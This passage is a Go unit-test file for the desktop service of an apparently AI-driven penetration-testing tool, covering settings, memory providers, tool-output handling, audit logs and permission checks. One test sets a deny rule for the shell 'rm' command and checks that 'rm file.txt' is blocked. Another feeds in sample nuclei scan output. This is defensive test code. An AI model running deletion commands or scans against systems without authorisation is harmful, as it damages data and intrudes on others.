package desktop

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"autopentest-go/internal/agentloop"
	"autopentest-go/internal/api"
	"autopentest-go/internal/constants"
	"autopentest-go/internal/memory"
	"autopentest-go/internal/query"
	"autopentest-go/internal/services"
	"autopentest-go/internal/tasks"
	"autopentest-go/internal/tools"
	"autopentest-go/internal/types"
)

type desktopFakeTool struct {
	name     string
	output   any
	err      error
	maxChars int
}

func desktopTestAPIMessageText(message api.Message) string {
	var b strings.Builder
	for _, block := range message.Content {
		b.WriteString(block.Text)
		if text, ok := block.Content.(string); ok {
			b.WriteString(text)
		}
	}
	return b.String()
}

func (t desktopFakeTool) Name() string { return t.name }
func (t desktopFakeTool) Aliases() []string {
	return nil
}
func (t desktopFakeTool) Description(context.Context, json.RawMessage, types.ToolOptions) (string, error) {
	return t.name, nil
}
func (t desktopFakeTool) InputSchema() types.ToolInputJSONSchema {
	return types.ToolInputJSONSchema{Type: "object"}
}
func (t desktopFakeTool) Call(context.Context, json.RawMessage, *types.ToolContext, types.CanUseToolFunc, *types.Message, func(any)) (*types.ToolResult, error) {
	return &types.ToolResult{Output: t.output, Error: t.err}, nil
}
func (t desktopFakeTool) IsEnabled() bool                        { return true }
func (t desktopFakeTool) IsConcurrencySafe(json.RawMessage) bool { return false }
func (t desktopFakeTool) IsReadOnly(json.RawMessage) bool        { return true }
func (t desktopFakeTool) IsDestructive(json.RawMessage) bool     { return false }
func (t desktopFakeTool) CheckPermissions(context.Context, json.RawMessage, *types.ToolContext) (*types.PermissionResult, error) {
	return &types.PermissionResult{Behavior: types.PermissionBehaviorAllow}, nil
}
func (t desktopFakeTool) UserFacingName(json.RawMessage) string { return t.name }
func (t desktopFakeTool) MapToolResultToAPI(content any, toolUseID string) (any, error) {
	return map[string]any{"type": "tool_result", "tool_use_id": toolUseID, "content": content}, nil
}
func (t desktopFakeTool) RenderToolUseMessage(json.RawMessage, types.ToolRenderOptions) string {
	return t.name
}
func (t desktopFakeTool) MaxResultSizeChars() int { return t.maxChars }

func writeToolRepositorySkillForTest(t *testing.T, repo ToolRepository) {
	t.Helper()
	if err := os.MkdirAll(repo.LocalPath, 0755); err != nil {
		t.Fatalf("mkdir skill dir: %v", err)
	}
	content := fmt.Sprintf(`---
name: %s
description: Use %s for security testing.
---

# %s

Use repository-specific guidance.
`, toolRepositorySkillName(repo), repo.Name, repo.Name)
	if err := os.WriteFile(filepath.Join(repo.LocalPath, "SKILL.md"), []byte(content), 0644); err != nil {
		t.Fatalf("write SKILL.md: %v", err)
	}
}

func waitForToolRepositoryEvent(t *testing.T, ch <-chan ToolRepositoryProgressEvent, predicate func(ToolRepositoryProgressEvent) bool) ToolRepositoryProgressEvent {
	t.Helper()
	deadline := time.After(2 * time.Second)
	for {
		select {
		case event := <-ch:
			if predicate(event) {
				return event
			}
		case <-deadline:
			t.Fatal("timed out waiting for tool repository event")
		}
	}
}

func newTestService(t *testing.T) *Service {
	t.Helper()
	tmp := t.TempDir()
	t.Setenv("AUTOPENTEST_HOME", tmp)
	return NewServiceWithConfig(ServiceConfig{
		SettingsPath: filepath.Join(tmp, "settings.json"),
	})
}

func newMemoryServiceForTest(t *testing.T, dir string) *memory.Service {
	t.Helper()
	service, err := memory.NewService(memory.ServiceConfig{
		Path:     filepath.Join(dir, "memory.db"),
		Settings: memory.DefaultSettings(),
	})
	if err != nil {
		t.Fatalf("memory.NewService() error = %v", err)
	}
	t.Cleanup(func() {
		_ = service.Close()
	})
	return service
}

func TestDesktopAppSaveSettingsPersistsAndNormalizes(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	app.settingsPath = filepath.Join(tmp, "settings.json")

	settings := AppSettings{
		Provider:     api.ProviderOpenAI,
		BaseURL:      "https://example.test/v1",
		APIKey:       "test-key",
		Model:        "mimo-v2.5-pro",
		MaxTurns:     12,
		MaxTurnsMode: maxTurnsModeFixed,
		Cwd:          tmp,
	}
	if err := app.SaveSettings(settings); err != nil {
		t.Fatalf("SaveSettings() error = %v", err)
	}

	loaded, err := app.loadSettings()
	if err != nil {
		t.Fatalf("loadSettings() error = %v", err)
	}
	if loaded.Provider != settings.Provider ||
		loaded.BaseURL != settings.BaseURL ||
		loaded.APIKey != settings.APIKey ||
		loaded.Model != settings.Model ||
		loaded.MaxTurns != settings.MaxTurns ||
		loaded.MaxTurnsMode != settings.MaxTurnsMode ||
		loaded.Cwd != settings.Cwd ||
		loaded.Language == "" ||
		loaded.PermissionMode == "" ||
		loaded.SandboxMode == "" ||
		len(loaded.PermissionRules) == 0 {
		t.Fatalf("loaded settings = %#v, want %#v", loaded, settings)
	}

	info, err := os.Stat(app.settingsPath)
	if err != nil {
		t.Fatalf("stat settings file: %v", err)
	}
	if info.Mode().Perm() != 0600 {
		t.Fatalf("settings permissions = %v, want 0600", info.Mode().Perm())
	}
}

func TestDesktopAppDefaultsProviderFields(t *testing.T) {
	app := newTestService(t)
	got := app.withResolvedDefaults(AppSettings{
		Provider: api.ProviderOpenAI,
		Model:    "mimo-v2.5-pro",
	})
	if got.BaseURL != api.DefaultOpenAIBaseURL {
		t.Fatalf("base URL = %q, want %q", got.BaseURL, api.DefaultOpenAIBaseURL)
	}
	if got.MaxTurns <= 0 {
		t.Fatalf("max turns = %d, want positive", got.MaxTurns)
	}
	if got.MaxTurnsMode != maxTurnsModeAuto {
		t.Fatalf("max turns mode = %q, want auto", got.MaxTurnsMode)
	}
	if got.Cwd == "" {
		t.Fatal("cwd is empty")
	}
	if got.Language != "zh-CN" {
		t.Fatalf("language = %q, want zh-CN", got.Language)
	}
	if got.SandboxMode != "workspace" {
		t.Fatalf("sandbox mode = %q, want workspace", got.SandboxMode)
	}
	if got.PermissionMode != desktopPermissionModeAsk {
		t.Fatalf("permission mode = %q, want ask", got.PermissionMode)
	}
	if len(got.ToolRepositories) == 0 {
		t.Fatal("built-in tool repositories are missing")
	}
	if !got.DangerousCommandConfirm {
		t.Fatal("dangerous command confirmation disabled by default")
	}
}

func TestLegacySettingsMigrateSmallToolLimitToAutoDefault(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	app.settingsPath = filepath.Join(tmp, "settings.json")
	data := []byte(`{
		"provider": "openai",
		"baseUrl": "https://example.test/v1",
		"apiKey": "test-key",
		"model": "mimo-v2.5-pro",
		"maxTurns": 20,
		"cwd": "/tmp"
	}`)
	if err := os.WriteFile(app.settingsPath, data, 0600); err != nil {
		t.Fatalf("write settings: %v", err)
	}

	loaded, err := app.loadSettings()
	if err != nil {
		t.Fatalf("loadSettings() error = %v", err)
	}
	if loaded.MaxTurns != defaultMaxToolTurnsPerMessage {
		t.Fatalf("max turns = %d, want %d", loaded.MaxTurns, defaultMaxToolTurnsPerMessage)
	}
	if loaded.MaxTurnsMode != maxTurnsModeAuto {
		t.Fatalf("max turns mode = %q, want auto", loaded.MaxTurnsMode)
	}
}

func TestLegacyMemorySettingsEnableHumanRulesAndAddEmptyConfigField(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	app.settingsPath = filepath.Join(tmp, "settings.json")
	data := []byte(`{
		"provider": "openai",
		"baseUrl": "https://example.test/v1",
		"apiKey": "test-key",
		"model": "mimo-v2.5-pro",
		"cwd": "/tmp",
		"memory": {
			"enabled": true,
			"useMemories": true,
			"autoGenerate": true,
			"useHumanRules": false,
			"vectorBackend": "sqlite",
			"embeddingProvider": "builtin",
			"embeddingDimensions": 384,
			"summarizerProvider": "main_provider",
			"maxInjectedTokens": 4000
		}
	}`)
	if err := os.WriteFile(app.settingsPath, data, 0600); err != nil {
		t.Fatalf("write settings: %v", err)
	}

	loaded, err := app.loadSettings()
	if err != nil {
		t.Fatalf("loadSettings() error = %v", err)
	}
	if !loaded.Memory.UseHumanRules {
		t.Fatalf("useHumanRules = false, want migrated default true")
	}
	if loaded.Memory.HumanRules != "" {
		t.Fatalf("humanRules = %q, want empty", loaded.Memory.HumanRules)
	}
	if err := app.saveSettings(loaded); err != nil {
		t.Fatalf("saveSettings() error = %v", err)
	}
	saved, err := os.ReadFile(app.settingsPath)
	if err != nil {
		t.Fatalf("read settings: %v", err)
	}
	if !strings.Contains(string(saved), `"humanRules": ""`) {
		t.Fatalf("saved settings missing empty humanRules field: %s", saved)
	}
}

func TestMemorySettingsForServiceOpenAIMainProvider(t *testing.T) {
	settings := memorySettingsForService(AppSettings{
		Provider: api.ProviderOpenAI,
		BaseURL:  "https://models.example/v1",
		APIKey:   "main-key",
		Model:    "gpt-main",
		Memory: memory.Settings{
			Enabled:             true,
			UseMemories:         true,
			AutoGenerate:        true,
			VectorBackend:       memory.VectorBackendSQLite,
			EmbeddingProvider:   memory.EmbeddingProviderMain,
			EmbeddingDimensions: memory.DefaultEmbeddingDimensions,
			RerankEnabled:       true,
			RerankProvider:      memory.EmbeddingProviderMain,
			SummarizerProvider:  memory.EmbeddingProviderMain,
			MaxInjectedTokens:   memory.DefaultMaxInjectedTokens,
		},
	})
	if settings.EmbeddingProvider != memory.EmbeddingProviderOpenAICompatible ||
		settings.EmbeddingBaseURL != "https://models.example/v1" ||
		settings.EmbeddingAPIKey != "main-key" ||
		settings.EmbeddingModel != "gpt-main" {
		t.Fatalf("embedding settings = %#v, want main OpenAI-compatible provider", settings)
	}
	if settings.RerankProvider != memory.EmbeddingProviderOpenAICompatible ||
		settings.RerankBaseURL != "https://models.example/v1" ||
		settings.RerankAPIKey != "main-key" ||
		settings.RerankModel != "gpt-main" {
		t.Fatalf("rerank settings = %#v, want main OpenAI-compatible provider", settings)
	}
	if settings.SummarizerModel != "gpt-main" {
		t.Fatalf("summarizer model = %q, want gpt-main", settings.SummarizerModel)
	}
}

func TestMemorySettingsForServiceDoesNotReuseAnthropicMainForEmbeddingOrRerank(t *testing.T) {
	settings := memorySettingsForService(AppSettings{
		Provider: api.ProviderAnthropic,
		BaseURL:  api.DefaultAnthropicBaseURL,
		APIKey:   "anthropic-key",
		Model:    "claude-sonnet",
		Memory: memory.Settings{
			Enabled:             true,
			UseMemories:         true,
			AutoGenerate:        true,
			VectorBackend:       memory.VectorBackendSQLite,
			EmbeddingProvider:   memory.EmbeddingProviderMain,
			EmbeddingDimensions: memory.DefaultEmbeddingDimensions,
			RerankEnabled:       true,
			RerankProvider:      memory.EmbeddingProviderMain,
			SummarizerProvider:  memory.EmbeddingProviderMain,
			MaxInjectedTokens:   memory.DefaultMaxInjectedTokens,
		},
	})
	if settings.EmbeddingProvider != memory.EmbeddingProviderBuiltin {
		t.Fatalf("embedding provider = %q, want builtin fallback for Anthropic main provider", settings.EmbeddingProvider)
	}
	if settings.RerankProvider != "" {
		t.Fatalf("rerank provider = %q, want disabled fallback for Anthropic main provider", settings.RerankProvider)
	}
	if settings.SummarizerProvider != memory.EmbeddingProviderMain || settings.SummarizerModel != "claude-sonnet" {
		t.Fatalf("summarizer settings = %#v, want main Anthropic summarizer", settings)
	}
}

func TestMemorySettingsForServiceOllamaExplicitProviders(t *testing.T) {
	settings := memorySettingsForService(AppSettings{
		Provider: api.ProviderAnthropic,
		BaseURL:  api.DefaultAnthropicBaseURL,
		Model:    "claude-sonnet",
		Memory: memory.Settings{
			Enabled:             true,
			UseMemories:         true,
			AutoGenerate:        true,
			VectorBackend:       memory.VectorBackendSQLite,
			EmbeddingProvider:   memory.EmbeddingProviderOllama,
			EmbeddingBaseURL:    "http://localhost:11434",
			EmbeddingModel:      "nomic-embed-text",
			EmbeddingDimensions: memory.DefaultEmbeddingDimensions,
			RerankEnabled:       true,
			RerankProvider:      memory.EmbeddingProviderOllama,
			RerankModel:         "bge-reranker",
			SummarizerProvider:  memory.EmbeddingProviderOllama,
			SummarizerModel:     "llama3.1",
			MaxInjectedTokens:   memory.DefaultMaxInjectedTokens,
		},
	})
	if settings.EmbeddingProvider != memory.EmbeddingProviderOllama || settings.EmbeddingBaseURL != "http://localhost:11434" {
		t.Fatalf("embedding settings = %#v, want explicit Ollama /api/embed settings", settings)
	}
	if settings.MainProvider != api.ProviderOpenAI || settings.MainBaseURL != "http://localhost:11434/v1" || settings.SummarizerModel != "llama3.1" {
		t.Fatalf("summarizer settings = %#v, want Ollama OpenAI-compatible /v1 settings", settings)
	}
	if settings.RerankProvider != memory.EmbeddingProviderOllama || settings.RerankModel != "bge-reranker" {
		t.Fatalf("rerank settings = %#v, want explicit Ollama rerank settings", settings)
	}
}

func TestMemorySettingsNormalizeInvalidResidualProviders(t *testing.T) {
	settings := memory.NormalizeSettings(memory.Settings{
		Enabled:             true,
		UseMemories:         true,
		AutoGenerate:        true,
		VectorBackend:       memory.VectorBackendSQLite,
		EmbeddingProvider:   "leftover",
		EmbeddingDimensions: memory.DefaultEmbeddingDimensions,
		RerankEnabled:       true,
		RerankProvider:      memory.EmbeddingProviderBuiltin,
		SummarizerProvider:  memory.EmbeddingProviderBuiltin,
		MaxInjectedTokens:   memory.DefaultMaxInjectedTokens,
	})
	if settings.EmbeddingProvider != memory.EmbeddingProviderBuiltin {
		t.Fatalf("embedding provider = %q, want builtin fallback", settings.EmbeddingProvider)
	}
	if settings.SummarizerProvider != memory.EmbeddingProviderMain {
		t.Fatalf("summarizer provider = %q, want main_provider fallback", settings.SummarizerProvider)
	}
	if settings.RerankProvider != "" {
		t.Fatalf("rerank provider = %q, want cleared residual provider", settings.RerankProvider)
	}
}

func TestNormalizeMaxToolTurnsBounds(t *testing.T) {
	tests := []struct {
		value int
		want  int
	}{
		{0, defaultMaxToolTurnsPerMessage},
		{1, minMaxToolTurnsPerMessage},
		{42, 42},
		{999, maxMaxToolTurnsPerMessage},
	}
	for _, tt := range tests {
		if got := normalizeMaxToolTurns(tt.value); got != tt.want {
			t.Fatalf("normalizeMaxToolTurns(%d) = %d, want %d", tt.value, got, tt.want)
		}
	}
}

func TestNewStreamTurnBudgetUsesRuntimeModeAndSafetyLimit(t *testing.T) {
	budget := newStreamTurnBudget(AppSettings{
		MaxTurns:     85,
		MaxTurnsMode: maxTurnsModeAuto,
	})
	if budget.Mode() != maxTurnsModeAuto {
		t.Fatalf("mode = %q, want auto", budget.Mode())
	}
	if budget.MaxTurns() != 85 {
		t.Fatalf("max turns = %d, want 85", budget.MaxTurns())
	}
	if !budget.CanContinue(84) || budget.CanContinue(85) {
		t.Fatalf("CanContinue boundary failed")
	}
	if !strings.Contains(budget.FinalInstruction(), "实时自适应") {
		t.Fatalf("final instruction = %q, want adaptive wording", budget.FinalInstruction())
	}
	if !strings.Contains(budget.LimitSummary(), "实时自适应") {
		t.Fatalf("limit summary = %q, want adaptive wording", budget.LimitSummary())
	}
}

func TestNewStreamTurnBudgetFixedModeKeepsHardLimit(t *testing.T) {
	budget := newStreamTurnBudget(AppSettings{
		MaxTurns:     200,
		MaxTurnsMode: maxTurnsModeFixed,
	})
	if budget.Mode() != maxTurnsModeFixed {
		t.Fatalf("mode = %q, want fixed", budget.Mode())
	}
	if budget.MaxTurns() != maxMaxToolTurnsPerMessage {
		t.Fatalf("max turns = %d, want clamped max", budget.MaxTurns())
	}
	if !strings.Contains(budget.LimitSummary(), "工具轮次已达上限") {
		t.Fatalf("limit summary = %q, want fixed limit wording", budget.LimitSummary())
	}
}

func TestRunStreamToolUseBatchTruncatesLargeOutput(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	app.settings = app.withResolvedDefaults(AppSettings{
		Provider:       api.ProviderOpenAI,
		Model:          "gpt-4o-mini",
		Cwd:            tmp,
		PermissionMode: desktopPermissionModeFull,
	})
	app.auditPath = filepath.Join(tmp, "audit.log")
	app.memory = newMemoryServiceForTest(t, tmp)
	session := app.memory.StartSession()

	var emitted []ChatMessage
	app.events.EmitChat = func(message ChatMessage) {
		emitted = append(emitted, message)
	}

	registry := tools.NewToolRegistry()
	registry.Register(desktopFakeTool{
		name:     "LargeTool",
		output:   strings.Repeat("x", constants.DefaultMaxResultSizeChars+1000),
		maxChars: constants.DefaultMaxResultSizeChars,
	})

	messages := app.runStreamToolUseBatch(context.Background(), session.ID, "turn-1", "", registry, []api.ContentBlock{{
		Type:  "tool_use",
		ID:    "call_1",
		Name:  "LargeTool",
		Input: json.RawMessage(`{}`),
	}})

	if len(messages) != 1 {
		t.Fatalf("messages len = %d, want 1", len(messages))
	}
	content, _ := messages[0].Content[0].Content.(string)
	if len([]rune(content)) > constants.DefaultMaxResultSizeChars {
		t.Fatalf("API content length = %d, want <= %d", len([]rune(content)), constants.DefaultMaxResultSizeChars)
	}
	if !strings.Contains(content, "tool result truncated") {
		t.Fatalf("API content missing truncation notice")
	}
	if len(emitted) != 1 {
		t.Fatalf("emitted len = %d, want 1", len(emitted))
	}
	if emitted[0].Content != content {
		t.Fatalf("UI content differs from API content")
	}
}

func TestRunStreamToolUseBatchDefersBashEvidenceToAgentCuration(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	app.settings = app.withResolvedDefaults(AppSettings{
		Provider:       api.ProviderOpenAI,
		Model:          "gpt-4o-mini",
		Cwd:            tmp,
		PermissionMode: desktopPermissionModeFull,
	})
	app.auditPath = filepath.Join(tmp, "audit.log")
	app.memory = newMemoryServiceForTest(t, tmp)
	session := app.memory.StartSession()
	run, err := app.memory.StartTaskRun(context.Background(), memory.StartRunRequest{
		SessionID: session.ID,
		TurnID:    "turn-1",
		Goal:      "review nuclei output",
		Cwd:       tmp,
	})
	if err != nil {
		t.Fatalf("StartTaskRun() error = %v", err)
	}

	registry := tools.NewToolRegistry()
	registry.Register(desktopFakeTool{
		name: "Bash",
		output: strings.Join([]string{
			"==== nuclei_moodle.jsonl ====",
			"total 31 {'info': 30, 'medium': 1}",
			"[medium] behat-config matched at https://example.test/behat.yml.dist",
			"directory listing exposed; unrelated scanner diagnostics follow",
		}, "\n"),
	})

	app.runStreamToolUseBatch(context.Background(), session.ID, "turn-1", run.ID, registry, []api.ContentBlock{{
		Type:  "tool_use",
		ID:    "call_1",
		Name:  "Bash",
		Input: json.RawMessage(`{"command":"python3 summarize nuclei_moodle.jsonl"}`),
	}})

	items, err := app.memory.ListEvidence(session.ID)
	if err != nil {
		t.Fatalf("ListEvidence() error = %v", err)
	}
	if len(items) != 0 {
		t.Fatalf("live evidence = %#v, want Bash transcript deferred to evidence agent", items)
	}
	digest, err := app.memory.BuildRunDigest(context.Background(), run.ID)
	if err != nil {
		t.Fatalf("BuildRunDigest() error = %v", err)
	}
	if len(digest.Findings) == 0 {
		t.Fatalf("digest findings = %#v, want grounded Bash finding retained for agent curation", digest.Findings)
	}
}

func TestCompleteRunStartsEvidenceCurationWithoutWaitingForMemoryWriter(t *testing.T) {
	memoryStarted := make(chan struct{})
	evidenceStarted := make(chan struct{})
	releaseMemory := make(chan struct{})
	var memoryStartOnce sync.Once
	var evidenceStartOnce sync.Once
	var releaseMemoryOnce sync.Once

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		request := string(body)
		var content string
		switch {
		case strings.Contains(request, "background memory writer"):
			memoryStartOnce.Do(func() { close(memoryStarted) })
			select {
			case <-releaseMemory:
			case <-r.Context().Done():
				return
			}
			content = `{"actions":[{"action":"ignore","reason":"no durable memory"}]}`
		case strings.Contains(request, "evidence curator"):
			evidenceStartOnce.Do(func() { close(evidenceStarted) })
			content = `{"items":[{"title":"Exposed configuration file","evidence":"Nuclei matched an exposed configuration file at https://example.test/behat.yml.dist.","severity":"medium","target":"https://example.test","path":"/behat.yml.dist","toolName":"nuclei","source":"agent_summary","confidence":0.91}]}`
		default:
			http.Error(w, "unexpected summarizer prompt", http.StatusBadRequest)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(map[string]any{
			"choices": []map[string]any{{
				"index": 0,
				"message": map[string]any{
					"role":    "assistant",
					"content": content,
				},
				"finish_reason": "stop",
			}},
		})
	}))
	defer server.Close()
	defer releaseMemoryOnce.Do(func() { close(releaseMemory) })

	tmp := t.TempDir()
	app := newTestService(t)
	app.memory = newMemoryServiceForTest(t, tmp)
	settings := memory.DefaultSettings()
	settings.SummarizerProvider = memory.EmbeddingProviderOpenAICompatible
	settings.EmbeddingBaseURL = server.URL
	settings.EmbeddingAPIKey = "test-key"
	settings.SummarizerModel = "test-model"
	app.memory.UpdateSettings(settings)

	session := app.memory.StartSession()
	run, err := app.memory.StartTaskRun(context.Background(), memory.StartRunRequest{
		SessionID: session.ID,
		TurnID:    "turn-1",
		Goal:      "validate exposed configuration",
		Cwd:       tmp,
	})
	if err != nil {
		t.Fatalf("StartTaskRun() error = %v", err)
	}
	if err := app.memory.AddRunObservation(context.Background(), run.ID, memory.RunObservation{
		Type:      memory.ObservationSecurityFinding,
		Role:      "tool",
		ToolName:  "nuclei",
		ToolInput: `{"target":"https://example.test"}`,
		Text:      "[medium] behat-config matched at https://example.test/behat.yml.dist",
	}); err != nil {
		t.Fatalf("AddRunObservation() error = %v", err)
	}

	app.completeRunAndGenerateMemories(context.Background(), session.ID, run.ID, "Confirmed exposed configuration.", memory.RuleBundle{}, tmp)

	select {
	case <-memoryStarted:
	case <-time.After(2 * time.Second):
		t.Fatal("memory writer did not start")
	}
	select {
	case <-evidenceStarted:
	case <-time.After(750 * time.Millisecond):
		t.Fatal("evidence curator waited for the memory writer instead of starting independently")
	}
	releaseMemoryOnce.Do(func() { close(releaseMemory) })

	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		items, listErr := app.memory.ListEvidence(session.ID)
		if listErr != nil {
			t.Fatalf("ListEvidence() error = %v", listErr)
		}
		if len(items) == 1 && items[0].Source == "agent_summary" {
			return
		}
		time.Sleep(20 * time.Millisecond)
	}
	items, _ := app.memory.ListEvidence(session.ID)
	t.Fatalf("evidence = %#v, want one agent_summary entry", items)
}

func TestRunStreamToolUseBatchAuditsFailedToolDiagnostics(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	app.settings = app.withResolvedDefaults(AppSettings{
		Provider:       api.ProviderOpenAI,
		Model:          "gpt-4o-mini",
		Cwd:            tmp,
		PermissionMode: desktopPermissionModeFull,
	})
	app.auditPath = filepath.Join(tmp, "audit.log")
	app.memory = newMemoryServiceForTest(t, tmp)
	session := app.memory.StartSession()

	registry := tools.NewToolRegistry()
	registry.Register(desktopFakeTool{
		name:   "FailingTool",
		output: "NameError: name 's' is not defined",
		err:    errors.New("command failed: exit status 1"),
	})
	app.runStreamToolUseBatch(context.Background(), session.ID, "turn-1", "", registry, []api.ContentBlock{{
		Type:  "tool_use",
		ID:    "call_1",
		Name:  "FailingTool",
		Input: json.RawMessage(`{}`),
	}})

	data, err := os.ReadFile(app.auditPath)
	if err != nil {
		t.Fatalf("ReadFile(audit) error = %v", err)
	}
	lines := strings.Split(strings.TrimSpace(string(data)), "\n")
	var event map[string]any
	if err := json.Unmarshal([]byte(lines[len(lines)-1]), &event); err != nil {
		t.Fatalf("Unmarshal(audit) error = %v", err)
	}
	content, _ := event["content"].(string)
	for _, want := range []string{"NameError: name 's' is not defined", "[tool error] command failed: exit status 1"} {
		if !strings.Contains(content, want) {
			t.Fatalf("audit content = %q, want %q", content, want)
		}
	}
	if event["error"] != "command failed: exit status 1" {
		t.Fatalf("audit error = %#v", event["error"])
	}
}

func TestRunStreamToolUseBatchProjectsImageResult(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	app.settings = app.withResolvedDefaults(AppSettings{
		Provider:       api.ProviderOpenAI,
		Model:          "gpt-4o-mini",
		Cwd:            tmp,
		PermissionMode: desktopPermissionModeFull,
	})
	app.auditPath = filepath.Join(tmp, "audit.log")
	app.memory = newMemoryServiceForTest(t, tmp)
	session := app.memory.StartSession()

	var emitted []ChatMessage
	app.events.EmitChat = func(message ChatMessage) {
		emitted = append(emitted, message)
	}

	registry := tools.NewToolRegistry()
	registry.Register(desktopFakeTool{
		name:   "ScreenshotTool",
		output: "data:image/png;base64,AAAA",
	})

	messages := app.runStreamToolUseBatch(context.Background(), session.ID, "turn-1", "", registry, []api.ContentBlock{{
		Type:  "tool_use",
		ID:    "call_1",
		Name:  "ScreenshotTool",
		Input: json.RawMessage(`{}`),
	}})

	if len(messages) != 1 {
		t.Fatalf("messages len = %d, want 1", len(messages))
	}
	content, ok := messages[0].Content[0].Content.([]map[string]any)
	if !ok {
		t.Fatalf("API content = %T, want structured content blocks", messages[0].Content[0].Content)
	}
	foundImage := false
	for _, block := range content {
		if block["type"] == "image" {
			foundImage = true
		}
	}
	if !foundImage {
		t.Fatalf("API content missing image block: %#v", content)
	}
	if len(emitted) != 1 {
		t.Fatalf("emitted len = %d, want 1", len(emitted))
	}
	if emitted[0].Content != "[image output: image/png]" {
		t.Fatalf("UI content = %q, want image projection", emitted[0].Content)
	}
}

func TestCompactMessagesFallsBackLocallyWhenSummaryRequestFails(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	app.memory = newMemoryServiceForTest(t, tmp)
	app.settings = app.withResolvedDefaults(AppSettings{
		Provider: api.ProviderOpenAI,
		Model:    "gpt-4o-mini",
		Cwd:      tmp,
	})
	session := app.memory.StartSession()
	events := make(chan MemoryCompactEvent, 4)
	app.events.EmitMemoryCompact = func(event MemoryCompactEvent) {
		events <- event
	}

	messages := []api.Message{
		{Role: "user", Content: []api.ContentBlock{{Type: "text", Text: "完整检查这个项目代码"}}},
		{Role: "assistant", Content: []api.ContentBlock{{Type: "tool_use", ID: "call_1", Name: "Bash", Input: json.RawMessage(`{"command":"find . -type f"}`)}}},
		{Role: "user", Content: []api.ContentBlock{{Type: "tool_result", ToolUseID: "call_1", Content: strings.Repeat("internal/desktop/service.go\n", 20000)}}},
		{Role: "assistant", Content: []api.ContentBlock{{Type: "text", Text: "继续检查 memory 和 desktop 模块"}}},
		{Role: "user", Content: []api.ContentBlock{{Type: "text", Text: "继续"}}},
	}

	got, compacted, err := app.forceCompactMessages(context.Background(), session.ID, messages, app.settings, desktopPromptMode{Name: "default"})
	if err != nil {
		t.Fatalf("forceCompactMessages() error = %v", err)
	}
	if !compacted {
		t.Fatal("forceCompactMessages() compacted=false, want true")
	}
	if len(got) == 0 || !strings.Contains(messageText(got[0]), "This session is being continued") {
		t.Fatalf("first message is not compact continuation summary: %#v", got)
	}
	if services.EstimateCompactMessages(apiMessagesToCompactMessages(got)) >= services.EstimateCompactMessages(apiMessagesToCompactMessages(messages)) {
		t.Fatal("fallback compaction did not reduce estimated tokens")
	}
	loaded, err := app.memory.LoadSession(session.ID)
	if err != nil {
		t.Fatalf("OpenSession() error = %v", err)
	}
	if len(loaded.APIMessages) != len(got) {
		t.Fatalf("persisted api messages = %d, want %d", len(loaded.APIMessages), len(got))
	}
	foundDegraded := false
	for len(events) > 0 {
		event := <-events
		if event.Phase == "degraded" {
			foundDegraded = true
			break
		}
	}
	if !foundDegraded {
		t.Fatal("missing degraded compact event")
	}
}

func TestShrinkToolResultsForModelHistoryDoesNotMutateInput(t *testing.T) {
	original := strings.Repeat("x", compactRecentToolResultMaxChars+1000)
	messages := []api.Message{{
		Role: "user",
		Content: []api.ContentBlock{{
			Type:      "tool_result",
			ToolUseID: "call_1",
			Content:   original,
		}},
	}}

	got := shrinkToolResultsForModelHistory(messages, 200)
	content, _ := got[0].Content[0].Content.(string)
	if len([]rune(content)) > 200 {
		t.Fatalf("shrunk content length = %d, want <= 200", len([]rune(content)))
	}
	if messages[0].Content[0].Content != original {
		t.Fatal("input message was mutated")
	}
}

func TestCleanPersistedChatMessagesRemovesAssistantStart(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	app.memory = newMemoryServiceForTest(t, tmp)

	session, err := app.StartSession()
	if err != nil {
		t.Fatalf("StartSession() error = %v", err)
	}
	app.emitChatEventForSession(session.ID, ChatMessage{Type: "message", Role: "user", Content: "hi", Timestamp: 1})
	app.emitChatEventForSession(session.ID, ChatMessage{Type: "assistant_start", Role: "assistant", Timestamp: 2})
	app.emitChatEventForSession(session.ID, ChatMessage{Type: "result", Role: "system", Content: "done", Timestamp: 3})

	sessions, err := app.ListSessions()
	if err != nil {
		t.Fatalf("ListSessions() error = %v", err)
	}
	if len(sessions) != 1 {
		t.Fatalf("sessions = %#v, want one", sessions)
	}
	session, err = app.OpenSession(sessions[0].ID)
	if err != nil {
		t.Fatalf("OpenSession() error = %v", err)
	}
	for _, message := range session.Messages {
		if message.Type == "assistant_start" {
			t.Fatalf("assistant_start was not persisted: %#v", session.Messages)
		}
	}
}

func TestPermissionRulesPersistAndDeny(t *testing.T) {
	tmp := t.TempDir()
	app := newTestService(t)
	app.settingsPath = filepath.Join(tmp, "settings.json")
	app.auditPath = filepath.Join(tmp, "audit.log")

	settings := app.withResolvedDefaults(AppSettings{
		Provider: api.ProviderOpenAI,
		Model:    "mimo-v2.5-pro",
		Cwd:      tmp,
		PermissionRules: []DesktopPermissionRule{
			{Source: "project", Behavior: "deny", ToolName: "Bash", RuleContent: "command:rm"},
		},
	})
	if err := app.SaveSettings(settings); err != nil {
		t.Fatalf("SaveSettings() error = %v", err)
	}

	loaded, err := app.loadSettings()
	if err != nil {
		t.Fatalf("loadSettings() error = %v", err)
	}
	if len(loaded.PermissionRules) != 1 {
		t.Fatalf("loaded rules = %#v, want one rule", loaded.PermissionRules)
	}

	decision, err := app.checkToolPermission(context.Background(), "session", "turn", "tool", "Bash", json.RawMessage(`{"command":"rm file.txt"}`))
	if err != nil {
		t.Fatalf("checkToolPermission() error = %v", err)
	}
	if decision == nil || decision.Behavior != types.PermissionBehaviorDeny {
		t.Fatalf("decision = %#v, want deny", decision)
	}
}

func TestSessionPermissionRuleDoesNotPersist(t *testing.T) {
